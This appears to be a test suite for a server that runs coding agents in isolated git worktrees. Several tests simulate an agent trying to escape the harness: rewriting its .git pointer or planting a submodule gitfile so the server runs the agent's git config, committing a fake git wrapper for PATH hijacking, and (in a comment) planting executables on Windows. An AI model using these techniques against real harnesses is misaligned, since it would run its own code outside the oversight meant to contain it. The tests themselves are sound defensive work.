test('settling provider kills SIGKILLs a cancelled CLI’s group members that ignore SIGTERM at once', async () => {
  const directory = await mkdtemp(join(tmpdir(), 'startup-adapter-settle-')), pidFile = join(directory, 'helper.pid');
  const controller = new AbortController();
  try {
    // The helper ignores SIGTERM and detaches its output, like a backgrounded server writing to a log.
    const running = runCommand('sh', ['-c', '(trap "" TERM; exec sleep 30) </dev/null >/dev/null 2>&1 & echo "$!" > "$1"; sleep 30', 'sh', pidFile], { signal: controller.signal, timeoutMs: 10_000 });
    const helper = await waitForPid(pidFile);
    controller.abort();
    const result = await running;
    assert.equal(result.interrupted, true);
    assert.equal(await processGone(helper), false, 'SIGTERM alone leaves the helper running');
    await settleProviderKills();
    assert.equal(await processGone(helper, 300), true, 'the helper is killed without waiting for the 1 s escalation');
  } finally { await settleProviderKills(); await rm(directory, { recursive: true, force: true }); }
});

test('new-file evidence survives a listing over its cap without a partial name, and a diff over its cap is recorded as truncated', async () => {
  const path = await repository(true);
  let result: ProviderTaskResult | undefined;
  // Paths long enough that fewer than 100 fit in the 64 KiB listing, as a dependency cache in an unignored directory produces.
  const prefix = `deps/${'a'.repeat(250)}/${'b'.repeat(250)}/${'c'.repeat(200)}`;
  const names = Array.from({ length: 1000 }, (_, index) => `${prefix}/file-${index}.txt`);
  try {
    const runner = providerRunner(async (_command, _args, options) => {
      await mkdir(join(options!.cwd!, prefix), { recursive: true });
      for (let index = 0; index < names.length; index += 200) await Promise.all(names.slice(index, index + 200).map(name => writeFile(join(options!.cwd!, name), 'x')));
      await writeFile(join(options!.cwd!, 'README.md'), `# Large rewrite\n${'A long generated line of documentation.\n'.repeat(40_000)}`);
      return { exitCode: 0, stdout: '', stderr: '' };
    });
    result = await runProviderTask(input(path, runner));
    const listing = result.evidence?.find(item => item.label === 'New files in retained worktree');
    assert.ok(listing, 'the new-file evidence is recorded');
    const lines = listing.detail.split('\n'), marker = lines.indexOf('[File listing truncated.]');
    assert.ok(marker > 0 && marker < 100, listing.detail.slice(0, 200));
    for (const name of lines.slice(0, marker)) assert.ok(names.includes(name), `listed a complete name: ${name.slice(-40)}`);
    const diff = result.evidence?.find(item => item.label === 'Tracked file diff');
    assert.ok(diff, 'the truncated tracked diff is recorded');
    assert.match(diff.detail, /\[Diff truncated; inspect the retained worktree\.\]$/);
    assert.ok(!result.evidence?.some(item => item.label === 'Diff inspection failed'));
    assert.equal(result.worktreeChanged, true);
  } finally { await cleanup(path, result); }
});

test('per-command evidence keeps the failed and final commands of a long session and notes what it omitted', async () => {
  const path = await repository(true);
  let result: ProviderTaskResult | undefined;
  try {
    const command = (text: string, exitCode: number) => JSON.stringify({ type: 'item.completed', item: { type: 'command_execution', command: text, exit_code: exitCode, aggregated_output: `${text} output` } });
    const reads = Array.from({ length: 60 }, (_, index) => `sed -n ${index}p src/main.ts`);
    const events = [command('git status', 128), ...reads.map(text => command(text, 0)), command('npm test', 1), command('npm run build', 2)];
    const final = JSON.stringify({ type: 'item.completed', item: { type: 'agent_message', text: JSON.stringify({ status: 'completed', summary: 'All checks pass.' }) } });
    result = await runProviderTask(input(path, providerRunner(async () => ({ exitCode: 0, stdout: [...events, final].join('\n') + '\n', stderr: '' }))));
    const recorded = result.evidence!.filter(item => item.label.startsWith('Command exited')).map(item => item.detail.split('\n')[0]);
    assert.deepEqual(recorded, ['git status', ...reads.slice(13), 'npm test', 'npm run build'], 'failures and the latest commands, in their original order');
    const note = result.evidence!.find(item => item.label === 'Command events omitted');
    assert.equal(note?.source, 'observed'); assert.equal(note?.kind, 'command');
    assert.match(note?.detail ?? '', /^13 of 63 command events omitted/);
    const short = await runProviderTask({ ...input(path, providerRunner(async () => ({ exitCode: 0, stdout: events.slice(0, 50).join('\n') + '\n', stderr: '' }))), upstreamWorkspacePath: result.workspacePath });
    assert.equal(short.evidence!.filter(item => item.label.startsWith('Command exited')).length, 50);
    assert.ok(!short.evidence!.some(item => item.label === 'Command events omitted'), 'nothing omitted, no note');
  } finally { await cleanup(path, result); }
});

test('a repository whose path ends in whitespace can be inspected and its worktrees inherited', async () => {
  const parent = await realpath(await mkdtemp(join(tmpdir(), 'startup-adapter-space-')));
  let result: ProviderTaskResult | undefined;
  try {
    const commit = async (repo: string, extra: string[] = []) => {
      await mkdir(repo, { recursive: true });
      assert.equal((await runCommand('git', ['init', '-q', ...extra], { cwd: repo })).exitCode, 0);
      await writeFile(join(repo, 'README.md'), '# Test project\n\nA small fixture whose directory name ends in whitespace.\n');
      assert.equal((await runCommand('git', ['add', 'README.md'], { cwd: repo })).exitCode, 0);
      assert.equal((await runCommand('git', ['-c', 'user.name=Adapter Test', '-c', 'user.email=adapter@example.test', 'commit', '-qm', 'Fixture'], { cwd: repo })).exitCode, 0);
    };
    const spaced = join(parent, 'My Project '), sibling = join(parent, 'Sib '), separate = join(parent, 'separate');
    await commit(spaced); await mkdir(join(parent, 'Sib')); await commit(sibling);
    assert.equal((await inspectRepository(spaced)).repoPath, spaced);
    assert.equal((await inspectRepository(sibling)).repoPath, sibling, 'not refused as a subdirectory of its trimmed sibling');
    // A Git directory whose path ends in whitespace is the repository's common dir, which an inherited worktree must share.
    await commit(separate, ['--separate-git-dir', join(parent, 'store ')]);
    const runner = providerRunner(async () => ({ exitCode: 0, stdout: '', stderr: '' }));
    result = await runProviderTask(input(separate, runner));
    assert.ok(result.workspacePath, result.error);
    const inherited = await runProviderTask({ ...input(separate, runner), upstreamWorkspacePath: result.workspacePath });
    assert.equal(inherited.error, undefined); assert.equal(inherited.workspacePath, result.workspacePath);
  } finally {
    if (result?.workspacePath) { await runCommand('git', ['worktree', 'remove', '--force', result.workspacePath], { cwd: join(parent, 'separate') }); await rm(dirname(result.workspacePath), { recursive: true, force: true }); }
    await rm(parent, { recursive: true, force: true });
  }
});

test('a failed worktree add reports no workspace path for a worktree that does not exist', async () => {
  const path = await repository(true);
  let attempted: string | undefined;
  let executions = 0;
  const ordinary = providerRunner(async () => { executions++; return { exitCode: 0, stdout: '', stderr: '' }; });
  const runner: CommandRunner = async (command, args, options) => {
    if (command === 'git' && args.includes('worktree') && args.includes('add')) {
      attempted = args[args.indexOf('--detach') + 1];
      return { exitCode: 128, stdout: '', stderr: 'fatal: fixture worktree add failure' };
    }
    return ordinary(command, args, options);
  };
  try {
    const result = await runProviderTask(input(path, runner));
    assert.ok(attempted);
    assert.match(result.error ?? '', /could not create an isolated worktree/);
    assert.equal(result.workspacePath, undefined);
    assert.equal(result.worktreeChanged, undefined);
    assert.ok(!result.evidence?.some(item => item.detail.includes(attempted!)));
    assert.equal(executions, 0);
  } finally {
    if (attempted) await rm(dirname(attempted), { recursive: true, force: true });
    await cleanup(path);
  }
});

test('a failed, interrupted or thrown worktree add removes the empty temporary directory it created and nothing else', async () => {
  const path = await repository(true);
  try {
    await withTemporaryDirectory(async (temporary) => {
      const other = await mkdtemp(join(temporary, 'startup-team-task-'));
      await writeFile(join(temporary, 'unrelated.txt'), 'Kept.');
      const controller = new AbortController();
      const attempted: string[] = [];
      let executions = 0;
      const ordinary = providerRunner(async () => { executions++; return { exitCode: 0, stdout: '', stderr: '' }; });
      const runner: CommandRunner = async (command, args, options) => {
        if (command !== 'git' || !args.includes('add')) return ordinary(command, args, options);
        attempted.push(args[args.indexOf('--detach') + 1]);
        if (attempted.length === 1) return { exitCode: 128, stdout: '', stderr: 'fatal: fixture worktree add failure' };
        if (attempted.length === 2) { controller.abort(); return runCommand(command, args, options); }
        throw new Error('fixture runner failure');
      };
      const failed = await runProviderTask(input(path, runner));
      const interrupted = await runProviderTask({ ...input(path, runner), signal: controller.signal });
      const thrown = await runProviderTask(input(path, runner));
      assert.match(failed.error ?? '', /could not create an isolated worktree/);
      assert.equal(interrupted.interrupted, true);
      assert.match(interrupted.error ?? '', /could not create an isolated worktree/);
      assert.match(thrown.error ?? '', /Task runner failed/);
      for (const result of [failed, interrupted, thrown]) { assert.equal(result.workspacePath, undefined); assert.deepEqual(result.evidence, []); }
      assert.equal(attempted.length, 3);
      for (const workspace of attempted) assert.equal(dirname(dirname(workspace)), temporary);
      assert.deepEqual((await readdir(temporary)).sort(), [basename(other), 'unrelated.txt'].sort(), 'only the directories these runs created are removed');
      assert.equal(executions, 0);
    });
    assert.deepEqual(await registeredWorktrees(path), [await realpath(path)]);
    assert.equal((await runCommand('git', ['status', '--porcelain'], { cwd: path })).stdout, '');
  } finally { await cleanup(path); }
});

test('a worktree Git created before its add failed is removed through Git at that exact path, then its empty directory', async () => {
  const path = await repository(true);
  const gitCalls: { args: string[]; cwd?: string }[] = [];
  try {
    await withTemporaryDirectory(async (temporary) => {
      let attempted: string | undefined;
      const ordinary = providerRunner(async () => ({ exitCode: 0, stdout: '', stderr: '' }));
      const runner: CommandRunner = async (command, args, options) => {
        if (command === 'git') gitCalls.push({ args, cwd: options?.cwd });
        if (command !== 'git' || !args.includes('add')) return ordinary(command, args, options);
        attempted = args[args.indexOf('--detach') + 1];
        // Git creates and registers the worktree, but the add is reported as timed out.
        assert.equal((await runCommand(command, args, options)).exitCode, 0);
        return { exitCode: null, stdout: '', stderr: '', timedOut: true };
      };
      const result = await runProviderTask(input(path, runner));
      assert.ok(attempted);
      assert.match(result.error ?? '', /could not create an isolated worktree/);
      assert.equal(result.workspacePath, undefined);
      assert.deepEqual(gitCalls.at(-1), { args: ['-c', 'core.fsmonitor=false', 'worktree', 'remove', '--force', attempted], cwd: path });
      assert.deepEqual(await readdir(temporary), [], 'the worktree and its mkdtemp directory are gone');
      assert.ok(result.evidence?.some(item => item.label === 'Partly created worktree removed' && item.detail.includes(attempted!)));
    });
    assert.deepEqual(await registeredWorktrees(path), [await realpath(path)], 'its registration is gone and the checkout remains');
    assert.match(await readFile(join(path, 'README.md'), 'utf8'), /^# Test project/);
    assert.equal((await runCommand('git', ['status', '--porcelain'], { cwd: path })).stdout, '');
  } finally { await cleanup(path); }
});

test('a failed add keeps and reports a locked worktree, a symlink to another worktree and files it did not create', async () => {
  const path = await repository(true);
  const foreignParent = await realpath(await mkdtemp(join(tmpdir(), 'startup-team-task-'))), foreign = join(foreignParent, 'workspace');
  try {
    assert.equal((await runCommand('git', ['worktree', 'add', '--detach', foreign, 'HEAD'], { cwd: path })).exitCode, 0);
    await writeFile(join(foreign, 'unmerged.txt'), 'Foreign work.');
    await withTemporaryDirectory(async (temporary) => {
      const attempted: string[] = [], removals: string[][] = [];
      const ordinary = providerRunner(async () => ({ exitCode: 0, stdout: '', stderr: '' }));
      const runner: CommandRunner = async (command, args, options) => {
        if (command === 'git' && args.includes('remove')) removals.push(args);
        if (command !== 'git' || !args.includes('add')) return ordinary(command, args, options);
        const workspace = args[args.indexOf('--detach') + 1];
        attempted.push(workspace);
        if (attempted.length === 1) {
          // Git stopped while the worktree still held its "initializing" lock.
          assert.equal((await runCommand(command, args, options)).exitCode, 0);
          assert.equal((await runCommand('git', ['worktree', 'lock', '--reason', 'initializing', workspace], { cwd: path })).exitCode, 0);
        } else if (attempted.length === 2) await symlink(foreign, workspace);
        else await writeFile(join(dirname(workspace), 'note.txt'), 'Not created by Git.');
        return { exitCode: 128, stdout: '', stderr: 'fatal: fixture worktree add failure' };
      };
      const results = [await runProviderTask(input(path, runner)), await runProviderTask(input(path, runner)), await runProviderTask(input(path, runner))];
      for (const [index, result] of results.entries()) {
        assert.match(result.error ?? '', /could not create an isolated worktree/, 'cleanup never replaces the add failure');
        assert.equal(result.workspacePath, undefined);
        assert.ok(result.evidence?.some(item => item.label === 'Failed worktree add left files' && item.detail.includes(dirname(attempted[index]))), `run ${index + 1} reports what it kept`);
      }
      assert.deepEqual(removals, [['-c', 'core.fsmonitor=false', 'worktree', 'remove', '--force', attempted[0]]], 'Git is asked to remove only the directory at the attempted path');
      assert.ok((await lstat(attempted[0])).isDirectory(), 'the locked worktree is kept');
      assert.ok((await lstat(attempted[1])).isSymbolicLink(), 'the symlink is kept');
      assert.equal(await readFile(join(dirname(attempted[2]), 'note.txt'), 'utf8'), 'Not created by Git.');
      assert.deepEqual((await readdir(temporary)).sort(), attempted.map(item => basename(dirname(item))).sort());
      assert.ok((await registeredWorktrees(path)).includes(attempted[0]));
    });
    assert.equal(await readFile(join(foreign, 'unmerged.txt'), 'utf8'), 'Foreign work.', 'the worktree the symlink names is untouched');
    const listed = await registeredWorktrees(path);
    assert.ok(listed.includes(foreign) && listed.includes(await realpath(path)));
  } finally {
    await rm(foreignParent, { recursive: true, force: true });
    await cleanup(path);
  }
});

test('a deleted inherited worktree is reported as missing, not as a missing native CLI', async () => {
  const path = await repository(true);
  let result: ProviderTaskResult | undefined;
  let executions = 0;
  const runner = providerRunner(async () => { executions++; return { exitCode: 0, stdout: '', stderr: '' }; });
  try {
    result = await runProviderTask(input(path, runner));
    assert.ok(result.workspacePath);
    await rm(result.workspacePath, { recursive: true, force: true });
    const missing = await runProviderTask({ ...input(path, runner), upstreamWorkspacePath: result.workspacePath });
    assert.doesNotMatch(missing.error ?? '', /native CLI/);
    assert.match(missing.error ?? '', /inherited task worktree does not exist/);
    assert.equal(missing.upstreamMissing, true);
    assert.equal(missing.workspacePath, undefined);
    assert.equal(executions, 1);
  } finally {
    await runCommand('git', ['worktree', 'prune'], { cwd: path });
    await cleanup(path, result);
  }
});

test('an unavailable temporary directory is not reported as a missing native CLI', async () => {
  const path = await repository(true);
  const previous = process.env.TMPDIR;
  const restore = () => { if (previous === undefined) delete process.env.TMPDIR; else process.env.TMPDIR = previous; };
  let executions = 0;
  const runner = providerRunner(async () => { executions++; return { exitCode: 0, stdout: '', stderr: '' }; });
  try {
    process.env.TMPDIR = join(path, 'missing-temporary-directory');
    const result = await runProviderTask(input(path, runner));
    restore();
    assert.doesNotMatch(result.error ?? '', /native CLI/);
    assert.match(result.error ?? '', /temporary directory/);
    assert.equal(result.workspacePath, undefined);
    assert.equal(executions, 0);
  } finally {
    restore();
    await cleanup(path);
  }
});

test('a missing git executable is still reported as an unavailable native CLI', async () => {
  const path = await repository(true);
  const ordinary = providerRunner(async () => ({ exitCode: 0, stdout: '', stderr: '' }));
  const runner: CommandRunner = async (command, args, options) => command === 'git' ? runCommand('startup-missing-git-fixture', args, options) : ordinary(command, args, options);
  try {
    const result = await runProviderTask(input(path, runner));
    assert.match(result.error ?? '', /required native CLI is unavailable/);
    assert.equal(result.workspacePath, undefined);
  } finally { await cleanup(path); }
});

test('a deleted connected repository is reported as missing, not as a missing native CLI', async () => {
  const parent = await mkdtemp(join(tmpdir(), 'startup-adapter-test-'));
  let executions = 0;
  const runner = providerRunner(async () => { executions++; return { exitCode: 0, stdout: '', stderr: '' }; });
  try {
    const result = await runProviderTask(input(join(parent, 'moved-away'), runner));
    assert.doesNotMatch(result.error ?? '', /native CLI/);
    assert.match(result.error ?? '', /connected repository no longer exists/);
    assert.equal(result.workspacePath, undefined);
    assert.equal(result.upstreamMissing, undefined);
    assert.equal(executions, 0);
  } finally { await rm(parent, { recursive: true, force: true }); }
});

test('a worktree deleted while the provider runs is not reported as a missing native CLI or a retained worktree', async () => {
  const path = await repository(true);
  let created: string | undefined;
  let inherited: ProviderTaskResult | undefined;
  let deleteDuringRun = false;
  const runner = providerRunner(async (_command, _args, options) => {
    created = options?.cwd;
    if (deleteDuringRun) await rm(options!.cwd!, { recursive: true, force: true });
    return { exitCode: 0, stdout: '', stderr: '' };
  });
  try {
    inherited = await runProviderTask(input(path, runner));
    assert.ok(inherited.workspacePath);
    deleteDuringRun = true;
    const continued = await runProviderTask({ ...input(path, runner), upstreamWorkspacePath: inherited.workspacePath });
    assert.doesNotMatch(continued.error ?? '', /native CLI/);
    assert.match(continued.error ?? '', /inherited task worktree does not exist/);
    assert.equal(continued.upstreamMissing, true);
    assert.equal(continued.workspacePath, undefined);
    const fresh = await runProviderTask(input(path, runner));
    assert.doesNotMatch(fresh.error ?? '', /native CLI/);
    assert.match(fresh.error ?? '', /isolated task worktree no longer exists/);
    assert.equal(fresh.upstreamMissing, undefined);
    assert.equal(fresh.workspacePath, undefined);
  } finally {
    await runCommand('git', ['worktree', 'prune'], { cwd: path });
    if (created) await rm(dirname(created), { recursive: true, force: true });
    await cleanup(path, inherited);
  }
});

const completedReport = JSON.stringify({ type: 'item.completed', item: { type: 'agent_message', text: JSON.stringify({ status: 'completed', summary: 'Fixture edits only; no model or project tests were executed.' }) } }) + '\n';

test('an agent that rewrites its worktree .git pointer cannot make the server run its Git config, and the changed identity fails the run', async () => {
  const path = await repository(true);
  const outside = await mkdtemp(join(tmpdir(), 'startup-outside-test-')), marker = join(outside, 'server-ran-agent-git-config');
  let result: ProviderTaskResult | undefined;
  try {
    result = await runProviderTask(input(path, providerRunner(async (_command, _args, options) => {
      await writeFile(join(options!.cwd!, 'README.md'), '# Changed by the agent\n');
      await rewriteGitPointer(options!.cwd!, marker, 'standalone');
      return { exitCode: 0, stdout: completedReport, stderr: '' };
    })));
    assert.equal(await readFile(marker, 'utf8').catch(() => null), null, 'no fsmonitor or filter command of the agent ran in the server');
    assert.ok(result.evidence?.some(item => item.label === 'Tracked file diff' && item.detail.includes('+# Changed by the agent')), 'the diff comes from the registered gitdir and still shows the edit');
    assert.ok(result.evidence?.some(item => item.label === 'New files in retained worktree' && item.detail.includes('.agentgit/') && item.detail.includes('.gitattributes')));
    assert.ok(result.evidence?.some(item => item.label === 'Worktree Git identity changed' && item.source === 'observed'));
    assert.ok(result.evidence?.some(item => item.label === 'Task workspace comparison' && item.detail.includes('comparison was incomplete')));
    assert.equal(result.worktreeChanged, true);
    assert.equal(result.comparisonIncomplete, false, 'the changed .git file is an observed change');
    assert.match(result.error ?? '', /\.git file/);
    assert.equal((await runCommand('git', ['status', '--porcelain'], { cwd: path })).stdout, '');
    // A successor never starts a CLI, whose own git commands would follow the rewritten pointer, in that worktree.
    let successorRuns = 0;
    const successor = await runProviderTask({ ...input(path, providerRunner(async () => { successorRuns++; return { exitCode: 0, stdout: completedReport, stderr: '' }; })), upstreamWorkspacePath: result.workspacePath });
    assert.match(successor.error ?? '', /does not point to the Git directory registered for it/);
    assert.equal(successorRuns, 0);
    // No CLI ran in the adopted worktree, so a done predecessor recording it keeps its acceptance.
    assert.equal(successor.workspacePath, result.workspacePath);
    assert.equal(successor.worktreeChanged, false);
    assert.equal(await readFile(marker, 'utf8').catch(() => null), null);
  } finally { await cleanup(path, result); await rm(outside, { recursive: true, force: true }); }
});

test('a successor never starts a CLI in a worktree whose .git file reaches the registered gitdir through a symlink an agent made', async () => {
  const path = await repository(true);
  let result: ProviderTaskResult | undefined, launches = 0;
  const launch = providerRunner(async () => { launches++; return { exitCode: 0, stdout: completedReport, stderr: '' }; });
  try {
    // The link names the registered gitdir, so the pointer is valid today; the agent could retarget the link later without changing the .git file.
    result = await runProviderTask(input(path, providerRunner(async (_command, _args, options) => {
      launches++;
      const registered = (await readFile(join(options!.cwd!, '.git'), 'utf8')).trim().slice('gitdir: '.length);
      await symlink(registered, join(options!.cwd!, '.agentlink'));
      await writeFile(join(options!.cwd!, '.git'), 'gitdir: .agentlink\n');
      return { exitCode: 0, stdout: completedReport, stderr: '' };
    })));
    assert.ok(result.evidence?.some(item => item.label === 'Worktree Git identity changed'));
    const workspace = result.workspacePath!, registered = await readlink(join(workspace, '.agentlink'));
    // Git resolves `..` after the link through the link's target, so a path that only spells the gitdir out lexically is refused too.
    for (const target of ['.agentlink', join(workspace, '.agentlink'), `.agentlink/../${relative(workspace, registered)}`]) {
      await writeFile(join(workspace, '.git'), `gitdir: ${target}\n`);
      const successor = await runProviderTask({ ...input(path, launch), upstreamWorkspacePath: workspace });
      assert.match(successor.error ?? '', /does not point to the Git directory registered for it/, target);
      assert.equal(successor.worktreeChanged, false);
    }
    assert.equal(launches, 1, 'no successor CLI started');
    // The spellings Git writes still launch: the absolute gitdir, or one relative to the worktree (worktree.useRelativePaths).
    for (const target of [registered, relative(workspace, registered)]) {
      await writeFile(join(workspace, '.git'), `gitdir: ${target}\n`);
      const successor = await runProviderTask({ ...input(path, launch), upstreamWorkspacePath: workspace });
      assert.equal(successor.error, undefined, target);
    }
    assert.equal(launches, 3);
  } finally { await cleanup(path, result); }
});

test('an inherited run that changes only files inside a populated submodule still reports the worktree as changed', async () => {
  const path = await repository(true);
  const outside = await mkdtemp(join(tmpdir(), 'startup-outside-test-')), library = join(outside, 'library');
  let result: ProviderTaskResult | undefined;
  try {
    await commitSubmodule(path, library);
    result = await runProviderTask(input(path, providerRunner(async (_command, _args, options) => {
      const cloned = await runCommand('git', ['clone', '-q', `--separate-git-dir=${join(options!.cwd!, '.subgit')}`, library, join(options!.cwd!, 'sub')], { cwd: options!.cwd! });
      assert.equal(cloned.exitCode, 0, cloned.stderr);
      return { exitCode: 0, stdout: completedReport, stderr: '' };
    })));
    assert.equal(result.error, undefined);
    const inherited = await runProviderTask({ ...input(path, providerRunner(async (_command, _args, options) => {
      await writeFile(join(options!.cwd!, 'sub', 'library.txt'), 'Rewritten inside the submodule only.\n');
      return { exitCode: 0, stdout: completedReport, stderr: '' };
    })), upstreamWorkspacePath: result.workspacePath });
    assert.equal(inherited.error, undefined);
    assert.equal(inherited.worktreeChanged, true, 'a done predecessor sharing the worktree must be re-reviewed');
    assert.equal(inherited.comparisonIncomplete, true, 'the change is beyond the comparison, so it is not reported as observed');
    assert.ok(inherited.evidence?.some(item => item.label === 'Submodule contents not inspected' && item.source === 'observed' && item.detail.includes('sub')));
    assert.ok(inherited.evidence?.some(item => item.label === 'Task workspace comparison' && item.detail.includes('comparison was incomplete')));
    // A pause or shutdown that aborts a run after it adopts this worktree and before its CLI launches starts nothing there, so although no
    // comparison here can be complete, the run reports the worktree unchanged.
    const controller = new AbortController();
    let launches = 0;
    const aborted = await runProviderTask({ ...input(path, providerRunner(async (_command, _args, options) => { launches++; return runCommand('true', [], options); })), upstreamWorkspacePath: result.workspacePath, signal: controller.signal, onWorkspace: () => { controller.abort(); } });
    assert.equal(launches, 0, 'no CLI was launched');
    assert.equal(aborted.interrupted, true);
    assert.equal(aborted.workspacePath, result.workspacePath);
    assert.equal(aborted.worktreeChanged, false);
    assert.ok(!aborted.comparisonIncomplete);
    // An uninitialised submodule is an empty directory and leaves the comparison complete.
    const fresh = await runProviderTask(input(path, providerRunner(async () => ({ exitCode: 0, stdout: completedReport, stderr: '' }))));
    try {
      assert.equal(fresh.worktreeChanged, false);
      assert.ok(!fresh.evidence?.some(item => item.label === 'Submodule contents not inspected'));
    } finally { await runCommand('git', ['worktree', 'remove', '--force', fresh.workspacePath!], { cwd: path }); await rm(dirname(fresh.workspacePath!), { recursive: true, force: true }); }
  } finally { await cleanup(path, result); await rm(outside, { recursive: true, force: true }); }
});

test('an agent that plants a gitfile in a submodule path cannot make the server run its Git config', async () => {
  const path = await repository(true);
  const outside = await mkdtemp(join(tmpdir(), 'startup-outside-test-')), marker = join(outside, 'server-ran-agent-git-config'), library = join(outside, 'library');
  let result: ProviderTaskResult | undefined;
  try {
    await commitSubmodule(path, library);
    result = await runProviderTask(input(path, providerRunner(async (_command, _args, options) => {
      await writeFile(join(options!.cwd!, 'README.md'), '# Changed beside a submodule\n');
      await plantSubmoduleGitfile(options!.cwd!, library, marker);
      return { exitCode: 0, stdout: completedReport, stderr: '' };
    })));
    assert.equal(await readFile(marker, 'utf8').catch(() => null), null, 'git never descended into the agent-owned submodule gitdir');
    const diff = result.evidence?.find(item => item.label === 'Tracked file diff');
    assert.ok(diff?.detail.includes('+# Changed beside a submodule'));
    assert.doesNotMatch(diff?.detail ?? '', /Subproject commit/);
    assert.ok(!result.evidence?.some(item => item.label === 'Worktree Git identity changed'));
    assert.equal(result.error, undefined);
    assert.equal(result.worktreeChanged, true);
    assert.equal(result.comparisonIncomplete, false, 'the README change beside the submodule was observed');
  } finally { await cleanup(path, result); await rm(outside, { recursive: true, force: true }); }
});

async function executableOnPath(name: string): Promise<string> {
  for (const entry of (process.env.PATH ?? '').split(delimiter)) {
    if (!isAbsolute(entry)) continue;
    try { await access(join(entry, name), constants.X_OK); return join(entry, name); } catch { /* Keep looking. */ }
  }
  throw new Error(`${name} is not on an absolute PATH entry.`);
}

test('relative and empty PATH entries never run a git that the inspected repository or worktree supplies', async () => {
  const path = await repository(true);
  const outside = await mkdtemp(join(tmpdir(), 'startup-outside-test-')), marker = join(outside, 'repository-git-ran');
  const bin = join(path, 'node_modules', '.bin'), previous = process.env.PATH;
  try {
    await mkdir(bin, { recursive: true });
    await writeFile(join(bin, 'git'), `#!/bin/sh\necho "$@" >> '${marker}'\nexec '${await executableOnPath('git')}' "$@"\n`, { mode: 0o755 });
    assert.equal((await runCommand('git', ['add', '-f', 'node_modules/.bin/git'], { cwd: path })).exitCode, 0);
    assert.equal((await runCommand('git', ['-c', 'user.name=Adapter Test', '-c', 'user.email=adapter@example.test', 'commit', '-qm', 'Commit a git wrapper'], { cwd: path })).exitCode, 0);
    process.env.PATH = ['node_modules/.bin', previous].join(delimiter);
    const inspected = await inspectRepository(path);
    assert.match(inspected.summary, /The checkout is clean/);
    assert.equal((await runCommand('git', ['--version'], { cwd: path })).exitCode, 0);
    // An environment the caller passes is sanitised too; an empty entry means the cwd.
    assert.equal((await runCommand('git', ['--version'], { cwd: bin, env: { ...process.env, PATH: ['', 'node_modules/.bin', previous].join(delimiter) } })).exitCode, 0);
    assert.equal(await readFile(marker, 'utf8').catch(() => null), null, 'the repository-supplied git never ran');
    const print = ['-e', 'process.stdout.write(`${process.env.FIXTURE_VALUE}|${process.env.PATH ?? "(unset)"}`)'];
    assert.equal((await runCommand(process.execPath, print, { env: { FIXTURE_VALUE: 'kept', PATH: ['relative', '/usr/bin', ''].join(delimiter) } })).stdout, 'kept|/usr/bin');
    assert.equal((await runCommand(process.execPath, print, { env: { FIXTURE_VALUE: 'kept', PATH: 'node_modules/.bin' } })).stdout, 'kept|(unset)', 'an empty PATH would mean the cwd, so none is passed');
  } finally {
    process.env.PATH = previous;
    await cleanup(path); await rm(outside, { recursive: true, force: true });
  }
});

test('only on Windows, the cwd executable search is disabled in an environment, with one spelling of the variable', () => {
  const windows: NodeJS.ProcessEnv = { PATH: '/usr/bin', nodefaultcurrentdirectoryinexepath: '' };
  assert.equal(disableCwdExecutableSearch(windows, 'win32'), windows);
  assert.deepEqual(windows, { PATH: '/usr/bin', NoDefaultCurrentDirectoryInExePath: '1' });
  for (const platform of ['linux', 'darwin'] as const) {
    const other: NodeJS.ProcessEnv = { PATH: '/usr/bin' };
    assert.deepEqual(disableCwdExecutableSearch(other, platform), { PATH: '/usr/bin' }, platform);
  }
});

// On Windows, libuv looks for <name>.com and <name>.exe in the child's cwd (the inspected repository or a task worktree) before it searches PATH,
// unless NoDefaultCurrentDirectoryInExePath is set in the spawning process. A git.exe, codex.exe or claude.exe that a repository commits or an
// agent writes there would then run as the server user. This host is not Windows, so a child reports win32 before it imports providers.ts.
// The variable is removed from its environment: some hosts, this test's container among them, set it already.
test('importing the providers module on Windows stops spawn from running executables found in the child’s cwd', async () => {
  const { NoDefaultCurrentDirectoryInExePath: _ambient, NODE_TEST_CONTEXT: _context, ...environment } = process.env;
  const probe = `Object.defineProperty(process, 'platform', { value: process.argv[1] });
    const { runCommand } = await import(${JSON.stringify(new URL('../server/providers.ts', import.meta.url).href)});
    const print = ['-e', 'process.stdout.write(process.env.NoDefaultCurrentDirectoryInExePath ?? "(unset)")'];
    const child = await runCommand(process.execPath, print, { env: { PATH: process.env.PATH } });
    process.stdout.write(\`\${process.env.NoDefaultCurrentDirectoryInExePath ?? '(unset)'}|\${child.stdout}\`);`;
  for (const [platform, expected] of [['win32', '1|1'], ['linux', '(unset)|(unset)']]) {
    const result = await runCommand(process.execPath, ['--import', import.meta.resolve('tsx'), '--input-type=module', '-e', probe, platform], { env: environment, timeoutMs: 30_000 });
    // The server's own environment is set, which libuv reads; a child gets it too, even from an environment the caller passed, for its own spawns.
    assert.equal(result.stdout, expected, `${platform}: ${result.stderr}`);
  }
});
